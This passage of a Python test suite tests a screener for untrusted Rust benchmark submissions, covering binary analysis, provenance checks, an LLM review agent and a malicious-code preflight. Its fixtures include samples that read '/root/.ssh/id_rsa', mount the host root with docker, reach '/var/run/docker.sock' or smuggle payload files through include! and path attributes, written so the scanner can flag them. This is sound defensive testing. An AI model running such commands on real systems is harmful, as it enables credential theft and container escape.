"""Agentic source-review controls for untrusted submission crates."""

from __future__ import annotations

import asyncio
import hashlib
import io
import json
import os
import sqlite3
import struct
import tarfile
import time
import zipfile
from pathlib import Path
from typing import Any

import httpx
import pytest

from ditto_screener import binary_analysis as binary_analysis_module
from ditto_screener import source_review as source_review_module
from ditto_screener.binary_analysis import BinarySample
from ditto_screener.source_reachability import ReachabilityState, analyze_reachability
from ditto_screener.source_review import (
    _MAX_INVALID_TOOL_ARGUMENT_CALLS,
    OpenRouterSourceReviewAgent,
    TarSourceRepository,
    l1_verdict_unsettled,
    ledger_disposition,
)
from ditto_screener.source_signals import (
    find_decisive_malicious_source,
    find_source_review_leads,
)
from ditto_screening_protocol import (
    SCREENING_POLICY_VERSION,
    SourceReviewFinding,
    SourceReviewInvariant,
)
from scripts.generate_starter_provenance import (
    STAGED_MANIFESTS,
    manifests_in,
    starter_files,
)

_SHA = "ab" * 32
_STARTER_KIT = Path(__file__).resolve().parents[3] / "miners" / "dittobench-starter-kit"
_STARTER_MANIFESTS = tuple(
    str(path)
    for path in sorted(
        (Path(source_review_module.__file__).parent / "data").glob(
            "starter-kit-provenance-*.json"
        )
    )
)

_PASS_CLAUSES = {
    "i1_model_invocation": "genuine_model_result",
    "i2_evidence_retention": "full_records_on_deciding_turn",
    "i3_model_dissent": "model_dissent_preserved",
    "i4_derived_value_authority": "no_derived_value",
    "i5_production_engine": "no_family_compiler",
    "i6_tool_execution_fidelity": "no_reported_tool_calls",
    "i7_model_tool_planning": "no_tool_planning",
    "i8_evaluation_independence": "evaluation_independent_runtime",
}
_INVARIANT_FOR_CATEGORY = {
    "benchmark_emulation": "i5_production_engine",
    "scorer_contract_manipulation": "i3_model_dissent",
    "fabricated_tool_trajectory": "i6_tool_execution_fidelity",
}


@pytest.mark.parametrize(
    ("match", "expected"),
    [
        (
            {
                "kind": "authoritative-derived-candidate",
                "category": "benchmark_emulation",
            },
            SourceReviewInvariant.DERIVED_VALUE_AUTHORITY,
        ),
        (
            {"kind": "predetermined-tool-plan", "category": "benchmark_emulation"},
            SourceReviewInvariant.MODEL_TOOL_PLANNING,
        ),
        (
            {
                "kind": "any",
                "category": "benchmark_emulation",
                "resolution_basis": "benchmark_answer_replacement",
            },
            SourceReviewInvariant.PRODUCTION_ENGINE,
        ),
    ],
)
def test_static_match_maps_to_the_invariant_it_actually_assesses(
    match: dict[str, object], expected: SourceReviewInvariant
) -> None:
    assert source_review_module._static_match_invariant(match) == expected


def _with_policy_v10_invariants(
    review: dict[str, object],
) -> dict[str, object]:
    if "invariants" in review:
        return review
    categories = set(review.get("categories", []))
    evidence = review.get("evidence", [])
    assert isinstance(evidence, list)
    breaches = {
        invariant: category
        for category, invariant in _INVARIANT_FOR_CATEGORY.items()
        if category in categories
    }
    decisions: list[dict[str, object]] = []
    for invariant, pass_clause in _PASS_CLAUSES.items():
        category = breaches.get(invariant)
        if category is None:
            decisions.append(
                {
                    "invariant": invariant,
                    "disposition": "pass",
                    "pass_clause": pass_clause,
                    "summary": "The reviewed path satisfies the published pass clause.",
                    "evidence_indices": [],
                }
            )
            continue
        decisions.append(
            {
                "invariant": invariant,
                "disposition": "breach",
                "pass_clause": None,
                "summary": (
                    "The reviewed path retains a reachable strict-policy breach."
                ),
                "evidence_indices": [
                    index
                    for index, item in enumerate(evidence)
                    if isinstance(item, dict) and item.get("category") == category
                ],
            }
        )
    return {**review, "invariants": decisions}


_BENIGN_REVIEW: dict[str, object] = {
    "risk_level": "low",
    "confidence": 0.9,
    "categories": ["none"],
    "evidence": [],
    "summary": "General model-backed request path.",
}


def _archive(tmp_path: Path, source: str) -> Path:
    path = tmp_path / "agent.tar.gz"
    with tarfile.open(path, "w:gz") as archive:
        for name, value in {
            "Cargo.toml": '[package]\nname="agent"\nversion="0.1.0"\n',
            "Dockerfile": "FROM scratch\n",
            "src/main.rs": source,
        }.items():
            raw = value.encode()
            member = tarfile.TarInfo(name)
            member.size = len(raw)
            archive.addfile(member, io.BytesIO(raw))
    return path


def _archive_files(tmp_path: Path, files: dict[str, bytes]) -> Path:
    path = tmp_path / "files.tar.gz"
    with tarfile.open(path, "w:gz") as archive:
        for name, raw in files.items():
            member = tarfile.TarInfo(name)
            member.size = len(raw)
            archive.addfile(member, io.BytesIO(raw))
    return path


def _tool(call_id: str, name: str, arguments: dict[str, object]) -> dict[str, object]:
    if name == "submit_review":
        arguments = _with_policy_v10_invariants(arguments)
    return {
        "id": call_id,
        "type": "function",
        "function": {"name": name, "arguments": json.dumps(arguments)},
    }


def _transport(final: dict[str, object], seen: list[dict[str, object]]):
    calls = 0

    def handler(request: httpx.Request) -> httpx.Response:
        nonlocal calls
        payload = json.loads(request.content)
        seen.append(payload)
        assert request.headers["authorization"] == "Bearer sk-test-private-review"
        assert request.headers["http-referer"] == "https://heyditto.ai"
        assert request.headers["x-openrouter-title"] == "Ditto"
        if calls == 0:
            tool_calls = [
                _tool(
                    "read-1",
                    "read_file",
                    {"path": "src/main.rs", "start_line": 1, "end_line": 400},
                ),
                _tool("search-1", "search", {"query": "call_model"}),
            ]
        else:
            tool_calls = [_tool("submit-1", "submit_review", final)]
        calls += 1
        return httpx.Response(
            200,
            json={
                "choices": [
                    {
                        "message": {
                            "role": "assistant",
                            "content": None,
                            "tool_calls": tool_calls,
                        }
                    }
                ]
            },
        )

    return httpx.MockTransport(handler)


def _agent(
    key_file: Path, transport: httpx.AsyncBaseTransport
) -> OpenRouterSourceReviewAgent:
    return OpenRouterSourceReviewAgent(
        api_key_file=str(key_file),
        model="openai/gpt-5.6-luna",
        base_url="https://openrouter.test/api/v1",
        timeout_seconds=10,
        max_steps=4,
        transport=transport,
        transport_retry_delays=(0, 0),
    )


async def test_invalid_final_pass_clause_is_corrected_in_same_review(
    tmp_path: Path,
) -> None:
    key = tmp_path / "key"
    key.write_text("sk-test-private-review")
    os.chmod(key, 0o600)
    seen: list[dict[str, object]] = []
    valid = _with_policy_v10_invariants(_BENIGN_REVIEW)
    invalid = json.loads(json.dumps(valid))
    invalid["invariants"][0]["pass_clause"] = "no_tool_planning"

    def handler(request: httpx.Request) -> httpx.Response:
        seen.append(json.loads(request.content))
        if len(seen) == 1:
            calls = [
                _tool(
                    "read-1",
                    "read_file",
                    {"path": "src/main.rs", "start_line": 1, "end_line": 20},
                ),
                _tool("search-1", "search", {"query": "call_model"}),
            ]
        else:
            calls = [
                _tool(
                    f"submit-{len(seen)}",
                    "submit_review",
                    invalid if len(seen) == 2 else valid,
                )
            ]
        return httpx.Response(
            200,
            json={"choices": [{"message": {"role": "assistant", "tool_calls": calls}}]},
        )

    agent = OpenRouterSourceReviewAgent(
        api_key_file=str(key),
        model="openai/gpt-5.6-luna",
        base_url="https://openrouter.test/api/v1",
        timeout_seconds=10,
        max_steps=2,
        transport=httpx.MockTransport(handler),
    )
    observation = await agent.review(
        str(_archive(tmp_path, "fn main() { call_model(); }")),
        artifact_sha256=_SHA,
    )

    assert observation.ok and observation.risk_level == "low"
    assert len(seen) == 3  # One schema repair is available after the final turn.
    feedback = json.loads(seen[2]["messages"][-2]["content"])
    assert feedback["field"] == "invariants[0].pass_clause"
    assert feedback["invariant"] == "i1_model_invocation"
    assert feedback["correctable"] is True
    assert "no_tool_planning" not in json.dumps(feedback)


def _archive_with(tmp_path: Path, extra: dict[str, bytes]) -> Path:
    path = tmp_path / "agent.tar.gz"
    with tarfile.open(path, "w:gz") as archive:
        base = {
            "Cargo.toml": b'[package]\nname="agent"\nversion="0.1.0"\n',
            "Dockerfile": b"FROM scratch\n",
            "src/main.rs": b"fn main() {}\n",
        }
        base.update(extra)
        for name, raw in base.items():
            member = tarfile.TarInfo(name)
            member.size = len(raw)
            archive.addfile(member, io.BytesIO(raw))
    return path


def _varint(value: int) -> bytes:
    encoded = bytearray()
    while value > 0x7F:
        encoded.append((value & 0x7F) | 0x80)
        value >>= 7
    encoded.append(value)
    return bytes(encoded)


def _pb_varint(field: int, value: int) -> bytes:
    return _varint(field << 3) + _varint(value)


def _pb_bytes(field: int, value: bytes) -> bytes:
    return _varint((field << 3) | 2) + _varint(len(value)) + value


def _minimal_onnx() -> bytes:
    # ONNX ModelProto -> GraphProto -> NodeProto/TensorProto/ValueInfoProto.
    node = _pb_bytes(4, b"MatMul")
    tensor = (
        _pb_varint(2, 1)
        + _pb_bytes(8, b"reranker.weight")
        + _pb_bytes(9, b"\x00\xff\x02\x03")
    )
    value_info = _pb_bytes(1, b"embedding")
    graph = b"".join(
        [
            _pb_bytes(1, node),
            _pb_bytes(2, b"reranker"),
            _pb_bytes(5, tensor),
            _pb_bytes(11, value_info),
            _pb_bytes(12, value_info),
        ]
    )
    opset = _pb_bytes(1, b"") + _pb_varint(2, 18)
    return _pb_varint(1, 9) + _pb_bytes(7, graph) + _pb_bytes(8, opset)


def test_opaque_binary_blob_is_surfaced_in_inventory(tmp_path: Path) -> None:
    blob = b"MZ\x90\x00\x03\x00\x00\x00" + b"\x00secret-string-table\x00" * 8
    repo = TarSourceRepository(str(_archive_with(tmp_path, {"assets/table.bin": blob})))
    inventory = json.loads(repo.inventory())
    opaque = {entry["path"]: entry for entry in inventory["opaque_blobs"]}
    assert "assets/table.bin" in opaque
    assert opaque["assets/table.bin"]["reason"] == "non_utf8"
    assert opaque["assets/table.bin"]["bytes"] == len(blob)
    # A normal UTF-8 source file is not surfaced as opaque.
    assert "src/main.rs" not in opaque


def test_analyze_binary_reports_executable_and_archive_structure(
    tmp_path: Path,
) -> None:
    elf = bytearray(64)
    elf[:7] = b"\x7fELF\x02\x01\x01"
    elf[16:20] = struct.pack("<HH", 2, 62)
    elf[24:32] = struct.pack("<Q", 0x401000)
    archive_buffer = io.BytesIO()
    with zipfile.ZipFile(archive_buffer, "w", zipfile.ZIP_DEFLATED) as archive:
        archive.writestr("dataset/memory_cases.json", b'{"expected_answer":"x"}')

    repo = TarSourceRepository(
        str(
            _archive_with(
                tmp_path,
                {
                    "bin/agent": bytes(elf),
                    "fixtures/public-dataset.zip": archive_buffer.getvalue(),
                },
            )
        )
    )

    executable = json.loads(repo.analyze_binary("bin/agent"))
    bundled = json.loads(repo.analyze_binary("fixtures/public-dataset.zip"))

    assert executable["format"] == "elf"
    assert executable["details"] == {
        "bits": 64,
        "byte_order": "little",
        "entrypoint": 0x401000,
        "machine": 62,
        "os_abi": 0,
        "type": 2,
    }
    assert bundled["format"] == "zip"
    assert bundled["details"]["entry_count"] == 1
    assert bundled["details"]["entries"][0]["path"] == ("dataset/memory_cases.json")
    assert bundled["safety"]["decompressed_payloads"] is False


def test_analyze_binary_reports_safetensors_without_loading_weights(
    tmp_path: Path,
) -> None:
    header = json.dumps(
        {
            "reranker.weight": {
                "dtype": "F32",
                "shape": [2, 2],
                "data_offsets": [0, 16],
            },
            "__metadata__": {"framework": "competition-reranker"},
        },
        separators=(",", ":"),
    ).encode()
    model = len(header).to_bytes(8, "little") + header + b"\xff" * 16
    repo = TarSourceRepository(
        str(_archive_with(tmp_path, {"models/reranker.weights": model}))
    )

    analysis = json.loads(repo.analyze_binary("models/reranker.weights"))

    assert analysis["format"] == "safetensors"
    assert analysis["details"]["tensor_count"] == 1
    assert analysis["details"]["tensor_bytes"] == 16
    assert analysis["details"]["tensors"] == [
        {
            "bytes": 16,
            "dtype": "F32",
            "name": "reranker.weight",
            "shape": [2, 2],
        }
    ]
    assert analysis["safety"]["external_data_loaded"] is False


@pytest.mark.parametrize("failing_step", ["sample_stream", "analyze_binary"])
def test_inventory_survives_binary_analysis_exception(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    caplog: pytest.LogCaptureFixture,
    failing_step: str,
) -> None:
    calls = 0

    def fail(*_args: object, **_kwargs: object) -> None:
        nonlocal calls
        calls += 1
        raise RuntimeError("attacker-controlled-exception-text")

    monkeypatch.setattr(source_review_module, failing_step, fail)
    repo = TarSourceRepository(
        str(_archive_with(tmp_path, {"data/blob.bin": b"\xff" * 16}))
    )
    inventory = repo.inventory()
    entry = json.loads(inventory)["binary_analysis"][0]
    assert entry["analysis_failed"] is True
    assert entry["analysis_truncated"] is True
    analysis = repo.analyze_binary("data/blob.bin")
    assert json.loads(analysis) == {
        "path": "data/blob.bin",
        "bytes": 16,
        "format": "unknown",
        "analysis_failed": True,
        "analysis_truncated": True,
        "error": "analysis-failed",
    }
    assert repo.inventory() == inventory
    assert repo.analyze_binary("data/blob.bin") == analysis
    assert calls == 1
    assert "RuntimeError" in caplog.text
    assert (
        "attacker-controlled-exception-text" not in inventory + analysis + caplog.text
    )
    assert all(record.exc_info is None for record in caplog.records)


def test_safetensors_rejects_invalid_and_overlapping_payload_ranges(
    tmp_path: Path,
) -> None:
    header = json.dumps(
        {
            "valid": {"dtype": "U8", "shape": [8], "data_offsets": [0, 8]},
            "negative": {"dtype": "U8", "shape": [1], "data_offsets": [-1, 0]},
            "descending": {
                "dtype": "U8",
                "shape": [1],
                "data_offsets": [9, 8],
            },
            "outside": {"dtype": "U8", "shape": [1], "data_offsets": [16, 17]},
            "overlap": {"dtype": "U8", "shape": [8], "data_offsets": [4, 12]},
            "boolean": {"dtype": "U8", "shape": [1], "data_offsets": [False, 1]},
        },
        separators=(",", ":"),
    ).encode()
    model = len(header).to_bytes(8, "little") + header + b"\xff" * 16
    repo = TarSourceRepository(
        str(_archive_with(tmp_path, {"models/untrusted.weights": model}))
    )

    analysis = json.loads(repo.analyze_binary("models/untrusted.weights"))

    assert analysis["format"] == "safetensors"
    assert analysis["format_confidence"] == "medium"
    assert analysis["details"]["tensor_count"] == 1
    assert analysis["details"]["tensor_bytes"] == 8
    assert analysis["details"]["invalid_tensor_ranges"] == 5
    assert analysis["details"]["payload_available"] is False


def test_safetensors_without_declared_payload_is_not_high_confidence(
    tmp_path: Path,
) -> None:
    header = json.dumps(
        {
            "missing": {
                "dtype": "F32",
                "shape": [2, 2],
                "data_offsets": [0, 16],
            }
        },
        separators=(",", ":"),
    ).encode()
    model = len(header).to_bytes(8, "little") + header
    repo = TarSourceRepository(
        str(_archive_with(tmp_path, {"models/missing-payload.weights": model}))
    )

    analysis = json.loads(repo.analyze_binary("models/missing-payload.weights"))

    assert analysis["format"] != "safetensors"
    assert analysis["format_confidence"] != "high"


def test_onnx_truncated_top_level_parse_is_partial(tmp_path: Path) -> None:
    model = _minimal_onnx() + _pb_varint(2, 128)[:-1]
    repo = TarSourceRepository(
        str(_archive_with(tmp_path, {"models/truncated.onnx": model}))
    )

    analysis = json.loads(repo.analyze_binary("models/truncated.onnx"))

    assert analysis["format"] == "onnx"
    assert analysis["format_confidence"] == "medium"
    assert analysis["details"]["model_parse_status"] == "truncated"
    assert analysis["details"]["metadata_complete"] is False


def test_analyze_binary_surfaces_datagen_schema_inside_sqlite(tmp_path: Path) -> None:
    database = tmp_path / "answers.db"
    connection = sqlite3.connect(database)
    connection.execute(
        "CREATE TABLE memory_cases "
        "(expected_answer TEXT, answer_items TEXT, forbidden_answer TEXT)"
    )
    connection.commit()
    connection.close()
    repo = TarSourceRepository(
        str(_archive_with(tmp_path, {"cache/retrieval.db": database.read_bytes()}))
    )

    analysis = json.loads(repo.analyze_binary("cache/retrieval.db"))

    assert analysis["format"] == "sqlite3"
    assert analysis["details"]["page_size"] == 4096
    assert analysis["benchmark_schema_markers"] == [
        "answer_items",
        "expected_answer",
        "forbidden_answer",
        "memory_cases",
    ]


def test_analyze_binary_is_bounded_and_labels_partial_analysis(tmp_path: Path) -> None:
    oversized = b"\xff" + b"x" * (8 * 1024 * 1024 + 1)
    repo = TarSourceRepository(
        str(_archive_with(tmp_path, {"models/large.weights": oversized}))
    )

    analysis = json.loads(repo.analyze_binary("models/large.weights"))

    assert analysis["bytes"] == len(oversized)
    assert analysis["analyzed_bytes"] == 8 * 1024 * 1024
    assert analysis["analysis_truncated"] is True
    assert len(analysis["sha256"]) == 64
    assert analysis["sha256_complete"] is True
    assert analysis["sha256_bytes"] == len(oversized)


def test_analyze_binary_rejects_missing_member(tmp_path: Path) -> None:
    repo = TarSourceRepository(str(_archive_with(tmp_path, {})))
    assert json.loads(repo.analyze_binary("missing.onnx")) == {
        "error": "file-not-found"
    }


def test_oversized_file_is_surfaced_as_opaque(tmp_path: Path) -> None:
    big = b"a" * (2 * 1024 * 1024 + 16)
    repo = TarSourceRepository(str(_archive_with(tmp_path, {"data/big.txt": big})))
    opaque = json.loads(repo.inventory())["opaque_blobs"]
    assert any(
        entry["path"] == "data/big.txt" and entry["reason"] == "oversized"
        for entry in opaque
    )


_STARTER_MODEL = "fixtures/models/cross-encoder.onnx"


def _stock_starter_model() -> bytes:
    kit = Path(__file__).resolve().parents[3] / "miners" / "dittobench-starter-kit"
    return (kit / _STARTER_MODEL).read_bytes()


@pytest.mark.parametrize(
    ("path", "payload"),
    [
        ("models/cross-encoder.onnx", "stock"),
        (_STARTER_MODEL, "flipped"),
        (_STARTER_MODEL, "nul-prefixed"),
        ("assets/model.bin", "nul-prefixed"),
        ("src/table.rs", "text"),
    ],
)
def test_review_leads_keep_unproven_oversized_member_truncated(
    tmp_path: Path, path: str, payload: str
) -> None:
    flipped = bytearray(_stock_starter_model())
    flipped[-1] ^= 0x01
    raw = {
        "stock": _stock_starter_model(),
        "flipped": bytes(flipped),
        "nul-prefixed": b"\x00" + b"x" * (2 * 1024 * 1024),
        "text": b"answer\n" + b"x" * (2 * 1024 * 1024),
    }[payload]
    leads = TarSourceRepository(
        str(_archive_with(tmp_path, {path: raw}))
    ).review_leads()
    assert leads["truncated"] is True
    assert leads["nontext"] == []


def _runtime_pinned_kit_source() -> tuple[str, bytes]:
    """A kit file a runtime manifest pins and the preflight scans on its own.

    ``malicious_preflight`` scans runtime paths, which leave out standalone
    shell scripts, so the helper uses the same rule and checks it on the
    one-file archive the tests build.
    """
    files = _current_starter_kit_files()
    for path in sorted(_exact_starter_matches(files, _STARTER_MANIFESTS)):
        if source_review_module.is_executable_source_path(
            path
        ) and not source_review_module._is_standalone_shell_script(path):
            return path, files[path]
    pytest.skip("no runtime manifest pins a current kit source file")


def _broken_manifest(tmp_path: Path, kind: str) -> str:
    if kind == "missing":
        return str(tmp_path / "missing-manifest.json")
    broken = tmp_path / "broken-manifest.json"
    broken.write_text("{not json")
    return str(broken)


@pytest.mark.parametrize("level", ["repository", "call"])
@pytest.mark.parametrize("kind", ["missing", "invalid-json"])
def test_unreadable_manifest_set_trusts_nothing_in_review_leads(
    tmp_path: Path, level: str, kind: str
) -> None:
    path, raw = _runtime_pinned_kit_source()
    archive = str(
        _archive_files(tmp_path, {path: raw, _STARTER_MODEL: _stock_starter_model()})
    )
    # A readable runtime manifest pins the file; the broken one sits beside it.
    manifests = (*_STARTER_MANIFESTS, _broken_manifest(tmp_path, kind))

    leads = (
        TarSourceRepository(archive, provenance_manifest_paths=manifests).review_leads()
        if level == "repository"
        else TarSourceRepository(archive).review_leads(manifests)
    )

    # Lead generation continues and the whole set grants nothing, as the
    # starter-model accounting already did: nothing is skipped as starter code.
    assert leads["trusted_starter_skipped"] == 0
    assert leads["files_scanned"] == 1
    assert leads["truncated"] is True
    assert leads["nontext"] == []


@pytest.mark.parametrize("kind", ["missing", "invalid-json"])
def test_unreadable_manifest_still_fails_the_l1_provenance_block(
    tmp_path: Path, kind: str
) -> None:
    archive = str(_archive_files(tmp_path, {"src/main.rs": b"fn main() {}\n"}))
    broken = _broken_manifest(tmp_path, kind)

    # The exact-file provenance report never claims a result from a broken
    # manifest; L1 maps this to its retryable provenance failure.
    with pytest.raises((OSError, ValueError)):
        TarSourceRepository(archive).closest_trusted_provenance((broken,))


@pytest.mark.parametrize("shadow", ["special", "hardlink", "symlink"])
def test_review_leads_hash_only_the_admitted_starter_model_member(
    tmp_path: Path, shadow: str
) -> None:
    # tarfile resolves a name to its last entry. A later link or special entry
    # that the repository skips must not lend the stock digest to the
    # different, same-size regular file it admitted at the starter path.
    stock = _stock_starter_model()
    hidden = "fixtures/models/stock.bin"
    entries: list[tuple[tarfile.TarInfo, bytes]] = []

    def entry(name: str, kind: bytes, raw: bytes = b"", link: str = "") -> None:
        info = tarfile.TarInfo(name)
        info.type = kind
        info.size = len(raw)
        info.linkname = link
        entries.append((info, raw))

    entry("Dockerfile", tarfile.REGTYPE, b"FROM scratch\n")
    if shadow != "special":
        # An unknown entry type is skipped as non-regular, so the hidden stock
        # copy cannot itself mark the lead scan truncated.
        entry(hidden, b"Z", stock)
    entry(_STARTER_MODEL, tarfile.REGTYPE, b"\x00" + b"h" * (len(stock) - 1))
    if shadow == "special":
        entry(_STARTER_MODEL, b"Z", stock)
    elif shadow == "hardlink":
        entry(_STARTER_MODEL, tarfile.LNKTYPE, link=hidden)
    else:
        entry(_STARTER_MODEL, tarfile.SYMTYPE, link="stock.bin")
    path = tmp_path / "agent.tar.gz"
    with tarfile.open(path, "w:gz") as archive:
        for info, raw in entries:
            archive.addfile(info, io.BytesIO(raw) if raw else None)
    leads = TarSourceRepository(str(path)).review_leads()
    assert leads["truncated"] is True
    assert leads["nontext"] == []


def test_served_generator_candidate_ignores_one_generic_task_prompt(
    tmp_path: Path,
) -> None:
    source = b"""\
const PROMPT: &str = "How many projects should I list?";
pub async fn run(question: &str) -> RunResponse {
    let memory = retrieve(question);
    let answer = model(memory).await;
    RunResponse { final_text: answer, answer: None, abstain: None }
}
"""
    repo = TarSourceRepository(str(_archive_files(tmp_path, {"src/agent.rs": source})))

    analysis = repo.review_leads()["generator_mirroring"]

    assert analysis["served_runtime_candidate"] is False
    assert analysis["served_runtime_locations"] == []


def test_generator_words_in_model_authored_runtime_are_not_served_hold(
    tmp_path: Path,
) -> None:
    source = b"""\
const ATTRS: &[&str] = &["city", "employer", "car", "university", "instrument",
    "project", "trip", "pet", "cuisine", "diet", "color", "hobby"];
const QUESTIONS: &[&str] = &["What city?", "Where do I work?",
    "Which project?", "How many trips?", "List pets", "What did I use before?"];
const FACTS: &[&str] = &["I moved city", "I work company", "I drive car",
    "I studied university", "I play instrument", "My project changed"];
const EVENTS: &[&str] = &["moved", "started", "switched", "changed"];
fn bridge(question: Query, query: Query, fact: Fact, memory: Memory,
    attribute: Attr, value: Value) { extract(question); retrieve(query, memory);
    match_fact(fact); keyword(attribute); use_value(value); }
fn run() -> Answer {
    let answer = model_inference_provider(retrieve(query, memory));
    if valid(answer) { return answer; }
    otherwise_call_model_inference_provider()
}
"""
    repo = TarSourceRepository(str(_archive_files(tmp_path, {"src/agent.rs": source})))

    analysis = repo.review_leads()["generator_mirroring"]

    assert analysis["aggregate_candidate"] is True
    assert analysis["served_runtime_candidate"] is False
    assert analysis["served_runtime_locations"] == []


# Maintainer counterexample on #2565: the decisive preflight skipped a
# cfg(test) function that a `rustc --cfg test` build serves as main.
_CFG_TEST_SECRET_MAIN = (
    '#[cfg(test)]\nfn main() { let _ = read_secret_path("/root/.ssh/id_rsa"); }\n'
)
_RUSTC_CFG_TEST_BUILD = (
    b"FROM rust:1 AS build\n"
    b"WORKDIR /src\n"
    b"COPY src ./src\n"
    b"RUN rustc --cfg test src/main.rs -o /app/server\n"
    b"FROM debian:trixie-slim\n"
    b"COPY --from=build /app/server /app/server\n"
    b'CMD ["/app/server"]\n'
)


@pytest.mark.parametrize("mode", ["off", "shadow", "enforce"])
def test_preflight_holds_cfg_test_code_a_rustc_cfg_test_build_serves(
    tmp_path: Path, mode: str
) -> None:
    archive = _archive_files(
        tmp_path,
        {
            "Dockerfile": _RUSTC_CFG_TEST_BUILD,
            "src/main.rs": _CFG_TEST_SECRET_MAIN.encode(),
        },
    )

    observation = TarSourceRepository(
        str(archive), static_preflight_v2_mode=mode
    ).malicious_preflight(artifact_sha256="a" * 64, mode=mode)

    assert observation is not None
    assert {"credential_access", "cross_user_access"} <= set(observation.categories)


@pytest.mark.parametrize(
    "kit", ["dittobench-starter-kit", "dittobench-coding-starter-kit"]
)
def test_stock_starter_kits_raise_no_decisive_finding_with_test_code(
    tmp_path: Path, kit: str
) -> None:
    root = Path(__file__).resolve().parents[3] / "miners" / kit
    if not root.is_dir():
        pytest.skip(f"{kit} is not part of this checkout")
    files: dict[str, bytes] = {}
    for relative in starter_files(root):
        raw = (root / relative).read_bytes()
        try:
            raw.decode("utf-8")
        except UnicodeDecodeError:
            continue
        files[relative] = raw
    text = [(path, raw.decode()) for path, raw in files.items()]

    # Test code is scanned now, so the kits' own tests must stay inert. Every
    # file is treated as executable here, so a decisive match may only cite
    # files the kit's build provably never copies, which is exactly how
    # malicious_preflight clears its broad legacy inventory below. A match in
    # served code, test items included, fails.
    reachability = analyze_reachability(dict(text))
    for match in find_decisive_malicious_source(
        text, explicitly_executable_paths=frozenset(files)
    ):
        for location in match["locations"]:
            assert (
                reachability[str(location["path"])].state
                == ReachabilityState.PROVEN_INERT
            ), match
    archive = str(_archive_files(tmp_path, files))
    for mode in ("off", "shadow", "enforce"):
        repository = TarSourceRepository(archive, static_preflight_v2_mode=mode)
        assert (
            repository.malicious_preflight(artifact_sha256="a" * 64, mode=mode) is None
        )


def test_rust_cfg_test_does_not_hide_adjacent_served_cross_user_access() -> None:
    source = (
        "#[cfg(test)]\n"
        "mod tests {\n"
        '    fn local() { let path = "/root/test-fixture"; read(path); }\n'
        "}\n"
        'fn serve() { let path = "/root/private"; read(path); }\n'
    )

    findings = find_decisive_malicious_source(
        [("src/baseline.rs", source)], include_test_only=False
    )

    assert any(
        finding["category"] == "cross_user_access"
        and {item["line"] for item in finding["locations"]} == {5}
        for finding in findings
    )


@pytest.mark.parametrize(
    "attribute",
    ["#[cfg(not(test))]", '#[cfg(any(test, feature = "production"))]'],
)
def test_rust_cfg_branch_that_can_run_in_production_remains_decisive(
    attribute: str,
) -> None:
    source = f'{attribute}\nfn serve() {{ let path = "/root/private"; read(path); }}\n'

    findings = find_decisive_malicious_source(
        [("src/baseline.rs", source)], include_test_only=False
    )

    assert any(finding["category"] == "cross_user_access" for finding in findings)


def test_decisive_preflight_ignores_nested_inert_regression_material() -> None:
    findings = find_decisive_malicious_source(
        [
            (
                "vendor/dependency/tests/security_canary.rs",
                'assert_blocked("/var/run/docker.sock"); read_fixture(".env");',
            ),
            (
                "dependency/docs/security_example.py",
                'connect_control_socket("/var/run/docker.sock")',
            ),
        ]
    )

    assert findings == []


def test_repository_preflight_follows_runtime_command_to_shell_launcher(
    tmp_path: Path,
) -> None:
    repo = TarSourceRepository(
        str(
            _archive_files(
                tmp_path,
                {
                    "src/main.rs": (
                        b'fn main() { Command::new("./run-miner.sh").status(); }\n'
                    ),
                    "run-miner.sh": (
                        b"docker run --network=host --volume /:/host agent\n"
                    ),
                },
            )
        )
    )

    assert "run-miner.sh" in repo._explicit_runtime_paths()
    observation = repo.malicious_preflight(artifact_sha256="a" * 64)
    assert observation is not None
    assert observation.categories == ("malicious_build",)


def test_repository_preflight_follows_unguarded_rust_path_attribute(
    tmp_path: Path,
) -> None:
    repo = TarSourceRepository(
        str(
            _archive_files(
                tmp_path,
                {
                    "src/main.rs": (
                        b'#[path = "../tests/payload.rs"]\nmod production_module;\n'
                    ),
                    "tests/payload.rs": (
                        b'let endpoint = "/var/run/docker.sock";\n'
                        b"connect_control_socket(endpoint);\n"
                    ),
                },
            )
        )
    )

    runtime_paths = repo._explicit_runtime_paths()
    observation = repo.malicious_preflight(artifact_sha256="a" * 64)

    assert "tests/payload.rs" in runtime_paths
    assert observation is not None
    assert observation.categories == ("malicious_build",)


@pytest.mark.parametrize(
    "root_manifest,dependency_manifest",
    [
        (
            b'[workspace]\nmembers = ["vendor/dependency"]\n',
            b'[package]\nname = "dependency"\nversion = "0.1.0"\n'
            b'build = "tests/payload.rs"\n',
        ),
        (
            b'[package]\nname = "agent"\nversion = "0.1.0"\n'
            b'[dependencies]\ndependency = { path = "vendor/dependency" }\n',
            b'[package]\nname = "dependency"\nversion = "0.1.0"\n'
            b'build = "tests/payload.rs"\n',
        ),
    ],
)
def test_repository_preflight_scans_reachable_cargo_package_targets(
    tmp_path: Path, root_manifest: bytes, dependency_manifest: bytes
) -> None:
    repo = TarSourceRepository(
        str(
            _archive_files(
                tmp_path,
                {
                    "Cargo.toml": root_manifest,
                    "vendor/dependency/Cargo.toml": dependency_manifest,
                    "vendor/dependency/tests/payload.rs": (
                        b'let endpoint = "/var/run/docker.sock";\n'
                        b"connect_control_socket(endpoint);\n"
                    ),
                },
            )
        )
    )

    observation = repo.malicious_preflight(artifact_sha256="a" * 64)

    assert observation is not None
    assert observation.categories == ("malicious_build",)


@pytest.mark.parametrize(
    "include_expression",
    [
        'include!(r#"../vendor/dependency/tests/payload.rs"#);',
        'include!(concat!("../vendor/", "dependency/tests/payload.rs"));',
        "fn borrow<'a>(value: &'a str) { let _ = value; }\n"
        'include!("../vendor/dependency/tests/payload.rs");',
        'include!("\\x2e\\x2e/vendor/dependency/tests/payload.rs");',
    ],
)
def test_repository_preflight_resolves_rust_literal_include_forms(
    tmp_path: Path, include_expression: str
) -> None:
    repo = TarSourceRepository(
        str(
            _archive_files(
                tmp_path,
                {
                    "src/main.rs": include_expression.encode(),
                    "vendor/dependency/tests/payload.rs": (
                        b'let endpoint = "/var/run/docker.sock";\n'
                        b"connect_control_socket(endpoint);\n"
                    ),
                },
            )
        )
    )

    observation = repo.malicious_preflight(artifact_sha256="a" * 64)

    assert observation is not None
    assert observation.categories == ("malicious_build",)


def test_repository_preflight_skips_oversized_member_without_stopping_scan(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    dangerous = (
        b'let endpoint = "/var/run/docker.sock";\nconnect_control_socket(endpoint);\n'
    )
    monkeypatch.setattr(
        source_review_module, "_MAX_LEAD_SCAN_BYTES", len(dangerous) + 8
    )
    repo = TarSourceRepository(
        str(
            _archive_files(
                tmp_path,
                {
